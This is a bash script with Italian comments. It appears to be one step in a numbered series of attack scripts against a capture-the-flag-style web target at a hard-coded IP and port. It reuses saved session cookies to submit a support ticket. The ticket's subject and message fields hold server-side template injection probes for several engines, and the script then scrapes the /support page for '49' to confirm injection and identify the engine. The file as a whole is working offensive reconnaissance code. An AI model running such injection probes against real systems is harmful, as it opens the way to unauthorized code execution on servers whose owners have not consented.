#!/bin/bash
# Invia un ticket a /tickets con marcatori SSTI di vari motori, poi legge la tabella casi.
# Richiede cookies.txt (da 15_auth_recon.sh). Uso: ./17_ticket_probe.sh ["payload_subject"]
B="${B:-http://154.57.164.78:39263}"
COOKIES="cookies.txt"

if [[ ! -f "$COOKIES" ]]; then
  echo "[-] cookies.txt mancante. Esegui prima ./15_auth_recon.sh"
  exit 1
fi

# marcatore unico per ritrovare l'output; 7*7=49 se valutato
MARK="ZQX"
# payload multi-engine: EJS/Handlebars/Pug/Velocity/Jinja-like/Twig
SUBJECT="${1:-${MARK}{{7*7}}|\${7*7}|<%= 7*7 %>|#{7*7}|*{7*7}|${MARK}}"
MESSAGE="probe ${MARK} {{7*7}} \${7*7} <%= 7*7 %> #{7*7} ${MARK}"

echo "[*] Invio ticket con payload di probe..."
echo "    subject: ${SUBJECT}"
curl -s -o /dev/null -b "$COOKIES" "$B/tickets" \
  --data-urlencode "subject=${SUBJECT}" \
  --data-urlencode "message=${MESSAGE}" \
  --data-urlencode "issueType=Outage" \
  --data-urlencode "affectedService=Home fiber" \
  --data-urlencode "priority=Normal" \
  --data-urlencode "routerModel=LineWave LX-2200" \
  --data-urlencode "serviceAddress=LW-2048" \
  --data-urlencode "contactMethod=Portal reply"

echo "[*] Rileggo /support e cerco il risultato (atteso: 49 se SSTI)..."
echo "==================================================="
curl -s -b "$COOKIES" "$B/support" \
  | sed 's/<[^>]*>/ /g' \
  | tr -s ' ' \
  | grep -n "${MARK}\|49" 
echo "==================================================="
echo "[i] Leggi: se compare '49' -> SSTI confermata; nota tra quali marcatori sta (dice il motore)."
echo "    Se i marcatori restano letterali (es. {{7*7}}) -> niente SSTI in quel campo."
